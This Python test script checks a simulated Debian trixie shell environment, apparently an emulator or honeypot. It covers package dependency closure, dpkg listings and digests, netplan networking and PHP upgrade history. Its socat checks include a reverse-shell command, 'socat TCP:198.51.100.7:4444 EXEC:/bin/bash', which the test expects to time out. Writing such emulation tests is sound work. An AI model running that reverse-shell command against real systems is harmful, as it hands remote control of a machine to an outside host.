#!/usr/bin/env python3
"""Every package an installed package depends on is installed.

F265. `dpkg -s mariadb-server` named galera-4, rsync, perl, socat and
mariadb-server-core as hard dependencies, and `dpkg -l` had none of them;
70 packages' Depends went unmet across 43 installed packages. No dpkg ends
up in that state without --force, and `apt-get check` on such a box lists
every one of them. The closure trixie installs beneath this box's own set
(89 packages, refdiff batch 19) is installed now, file for file: lists in
dpkg's order, ELFs at the measured size, and trixie's own bytes for every
other file, so md5sum, dpkg -V and the .md5sums agree. lsof stays out on
purpose (F185), so mariadb-server's lsof is the one unmet relation.
"""

# Allow direct execution from any working directory.
import sys as _suite_sys
from pathlib import Path as _suite_path
_suite_root = _suite_path(__file__).resolve().parent.parent
for _suite_dir in (_suite_root / "data", _suite_root / "lib", _suite_root):
    _suite_sys.path.insert(0, str(_suite_dir))
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import closuredata  # noqa: E402
import fakeshell as fs  # noqa: E402

CHECKS, FAILS = [], []


def check(name, got, want):
    CHECKS.append(name)
    if got != want:
        FAILS.append(name)
        print("  FAIL %s\n       got  %r\n       want %r" % (name, got, want))
    else:
        print("  ok   %s" % name)


V = fs.VFS()


def run(cmd):
    sh = fs.Shell(vfs=V, user="root")
    sh.exec_mode = True
    out = sh.run(cmd)
    return out, "".join(sh._err), sh.last_rc


def stanzas():
    sh = fs.Shell(vfs=V, user="root")
    names = [n for n, _v, _a in sh._installed_packages()]
    out = run("dpkg -s " + " ".join(names))[0]
    recs = {}
    for blk in out.split("\n\n"):
        d, key = {}, None
        for ln in blk.splitlines():
            if ln.startswith(" ") and key:
                continue
            if ":" in ln:
                key, v = ln.split(":", 1)
                d[key] = v.strip()
        if "Package" in d:
            recs[d["Package"]] = d
    return names, recs


def main():
    names, recs = stanzas()
    check("dpkg -s answers for every installed package",
          sorted(set(names) - set(recs)), [])
    have = set(names)
    prov = set()
    for d in recs.values():
        for pv in d.get("Provides", "").split(","):
            if pv.strip():
                prov.add(pv.strip().split(" ")[0])
    unmet = []
    for p, d in sorted(recs.items()):
        for f in ("Pre-Depends", "Depends"):
            for grp in d.get(f, "").split(","):
                grp = grp.strip()
                if not grp:
                    continue
                alts = [a.strip().split(" ")[0].split(":")[0]
                        for a in grp.split("|")]
                if not any(a in have or a in prov for a in alts):
                    unmet.append("%s -> %s" % (p, grp))
    check("every Depends is installed, bar lsof (F185)", unmet,
          ["mariadb-server -> lsof"])

    # Same-source siblings carry one version, as a real upgrade leaves them.
    ver = {n: v for n, v, _a in fs.Shell.PACKAGES}
    check("mariadb's cores at mariadb-server's version",
          (ver["mariadb-server-core"], ver["mariadb-client-core"]),
          (ver["mariadb-server"], ver["mariadb-server"]))
    check("no arch:all package carries a binNMU",
          [n for n, v, a in fs.Shell.PACKAGES
           if a == "all" and re.search(r"\+b\d+$", v)], [])

    # Every listed path is on disk, bar what the excludes keep off it.
    missing = []
    for pkg in sorted(closuredata.LISTS):
        out = run("dpkg -L %s" % pkg)[0]
        for p in out.splitlines():
            # A dangling link is still there (nginx's modules link is); a
            # man page is listed though the excludes keep it off the disk.
            if p != "/." and p not in V.nodes and not V.exists(p) \
                    and not p.startswith("/usr/share/man/"):
                missing.append(p)
    check("dpkg -L of each closure package names files that exist",
          missing[:5], [])

    check("owners as trixie names them",
          run("dpkg -S /usr/sbin/mariadbd /usr/bin/mariadb /usr/bin/rsync "
              "/usr/bin/resolvectl /usr/bin/dbiprof /usr/bin/mariadb-admin")[0],
          "mariadb-server-core: /usr/sbin/mariadbd\n"
          "mariadb-client-core: /usr/bin/mariadb\n"
          "rsync: /usr/bin/rsync\n"
          "systemd-resolved: /usr/bin/resolvectl\n"
          "libdbi-perl:amd64: /usr/bin/dbiprof\n"
          "mariadb-client: /usr/bin/mariadb-admin\n")
    check("mysql is mariadb-client-core's link to mariadb",
          run("readlink /usr/bin/mysql; dpkg -S /usr/bin/mysql")[0],
          "mariadb\nmariadb-client-core: /usr/bin/mysql\n")

    # Trixie's bytes, and the digests dpkg keeps of them.
    pm = "usr/share/perl/5.40.1/strict.pm"
    got = run("cd / && md5sum %s" % pm)[0]
    want = run("grep ' %s$' /var/lib/dpkg/info/perl-modules-5.40.md5sums"
               % re.escape(pm))[0]
    check("a module's md5sum is the one dpkg recorded", got, want)
    check("...and it reads as perl", run("head -1 /" + pm)[0],
          "package strict;\n")
    check("dpkg -V of the new packages names nothing but excluded pages",
          [l for l in run("dpkg -V rsync perl-modules-5.40 mariadb-server-core"
                          " gawk socat; echo rc=$?")[0].splitlines()
           if not l.startswith("missing     /usr/share/man/")], ["rc=0"])
    check("a conffile is trixie's",
          run("md5sum /etc/default/rsync")[0].split()[0],
          "b8fd9efa75e2bda2583b0d7c0892a073")
    check("file(1) reads the packaged bytes",
          run("file /usr/share/perl/5.40.1/strict.pm")[0].split(": ", 1)[1]
          .strip().endswith("text"), True)

    auto = set(run("apt-mark showauto")[0].split())
    check("apt marks every closure package auto, bar the image's own",
          sorted(n for n, _v, _a in closuredata.PACKAGES
                 if (n in auto) == (n in closuredata.MANUAL)), [])

    # F161: networkd's lease comes from netplan, as on the genericcloud image.
    mac = fs.ETH_MAC
    check("cloud-init's netplan for a DHCP NIC (cloud-init 25.1.4, measured)",
          run("cat /etc/netplan/50-cloud-init.yaml")[0],
          'network:\n  version: 2\n  ethernets:\n    eth0:\n      match:\n'
          '        macaddress: "%s"\n      dhcp4: true\n'
          '      set-name: "eth0"\n' % mac)
    check("...mode 600, as cloud-init writes it",
          run("stat -c %a /etc/netplan/50-cloud-init.yaml")[0], "600\n")
    check("netplan generate's units, byte for byte",
          run("wc -c /run/systemd/network/10-netplan-eth0.link "
              "/run/systemd/network/10-netplan-eth0.network")[0],
          " 78 /run/systemd/network/10-netplan-eth0.link\n"
          "138 /run/systemd/network/10-netplan-eth0.network\n"
          "216 total\n")
    check("...the .network readable by networkd's group",
          run("stat -c '%a %U %G' "
              "/run/systemd/network/10-netplan-eth0.network")[0],
          "640 root systemd-network\n")
    check("networkctl lists the links, eth0 configured",
          run("networkctl")[0],
          "IDX LINK TYPE     OPERATIONAL SETUP\n"
          "  1 lo   loopback carrier     unmanaged\n"
          "  2 eth0 ether    routable    configured\n\n2 links listed.\n")
    check("networkctl status names the netplan units",
          "Network File: /run/systemd/network/10-netplan-eth0.network"
          in run("networkctl status eth0")[0], True)
    check("netplan.io owns netplan", run("dpkg -S /usr/sbin/netplan")[0],
          "netplan.io: /usr/sbin/netplan\n")
    check("no closure file was built after the box unpacked it",
          [p for p, n in V.nodes.items()
           if p in closuredata.NODES and closuredata.NODES[p][0] in "ez"
           and n.mtime > fs.time.time()][:3], [])

    # php is trixie-security's current release, reached the way a box
    # installed in July reaches it: one unattended run per release
    # (php8.4-common's changelog on VM 940, refdiff batch 23).
    check("every php8.4 package at 8.4.28-1~deb13u1",
          sorted(set(v for n, v, _a in fs.Shell.PACKAGES
                     if n.startswith("php8.4-"))), ["8.4.28-1~deb13u1"])
    # history.log rotates monthly: the walk is across all of its copies.
    hist = run("cd /var/log/apt && zcat -f $(ls history.log.*.gz | sort "
               "-t. -k3,3rn) history.log")[0]
    # From whichever release was current at this box's install (it moves
    # with BOOT_TS) to 8.4.28, one release at a time.
    _rel = [v for v, t in fs.PHP_RELEASES]
    _first = _rel.index(fs.php_release_at(fs.PKG_INSTALL_TS)[0])
    check("the history walks php from the install's release to today",
          [x for ln in hist.splitlines() if ln.startswith("Upgrade: ")
           for x in re.findall(r"php8\.4-cli:amd64 \(([^,]+), ([^)]+)\)",
                               ln)],
          list(zip(_rel[_first:], _rel[_first + 1:])))
    check("php's files: the 11-18 build, unpacked the morning after",
          run("stat -c %y /usr/bin/php8.4")[0][:29] + "|" +
          run("stat -c '%w' /usr/bin/php8.4")[0][:10],
          "2026-11-18 10:55:31.000000000|2026-11-19")
    check("php8.4-mysql is installed, its modules enabled for cli and fpm",
          run("dpkg -l php8.4-mysql | tail -1 | cut -c1-40; "
              "readlink /etc/php/8.4/fpm/conf.d/20-mysqli.ini")[0],
          "ii  php8.4-mysql   8.4.28-1~deb13u1 amd6\n"
          "/etc/php/8.4/mods-available/mysqli.ini\n")
    check("...and it is the box's own choice, not a dependency",
          "php8.4-mysql" in run("apt-mark showmanual")[0].split(), True)

    # The excludes keep man pages off the disk, not out of dpkg's lists:
    # debian:trixie with path-exclude=/usr/share/man/* (2026-11-24).
    check("/usr/share/man is there, and empty",
          run("ls -A /usr/share/man; echo rc=$?")[0], "rc=0\n")
    check("dpkg -L still names ls(1)",
          "/usr/share/man/man1/ls.1.gz" in run("dpkg -L coreutils")[0], True)
    check("...dpkg -S finds it", run("dpkg -S /usr/share/man/man1/ls.1.gz")[0],
          "coreutils: /usr/share/man/man1/ls.1.gz\n")
    check("...the md5sums keep its line",
          run("grep -c ' usr/share/man/man1/ls.1.gz$' "
              "/var/lib/dpkg/info/coreutils.md5sums")[0], "1\n")
    _v = run("dpkg -V coreutils; echo rc=$?")[0]
    check("dpkg -V: the directory, then each page, missing; rc 0",
          (_v.splitlines()[:2], _v.endswith("rc=0\n")),
          (["missing     /usr/share/man/man1",
            "missing     /usr/share/man/man1/arch.1.gz"], True))
    _all = run("dpkg -V")[0].splitlines()
    check("everything dpkg -V calls missing is an excluded path",
          [l for l in _all if not l.startswith("missing     /usr/share/man/")
           ][:5], [])

    # socat by its two addresses: a connect times out here (no egress), a
    # wrong count names the count, STDIO to EXEC runs it.
    out, err, rc = run("socat a b c")
    check("socat counts its addresses",
          bool(re.search(r"socat\[\d+\] E exactly 2 addresses required "
                         r"\(there are 3\)", err)), True)
    check("socat - EXEC:id relays", run("socat - EXEC:id")[0],
          "uid=0(root) gid=0(root) groups=0(root)\n")
    out, err, rc = run("socat TCP:198.51.100.7:4444 EXEC:/bin/bash")
    check("socat's connect fails the way it says it",
          (bool(re.search(r"E connect\(5, AF=2 198\.51\.100\.7:4444, 16\): "
                          r"Connection timed out$", err.strip())), rc),
          (True, 1))
    check("shasum hashes stdin, by name and by path",
          (run("printf abc | shasum")[0], run("printf abc | /usr/bin/shasum")[0]),
          ("a9993e364706816aba3e25717850c26c9cd0d89d  -\n",) * 2)

    print("closuretest: %d checks, %d failed" % (len(CHECKS), len(FAILS)))
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
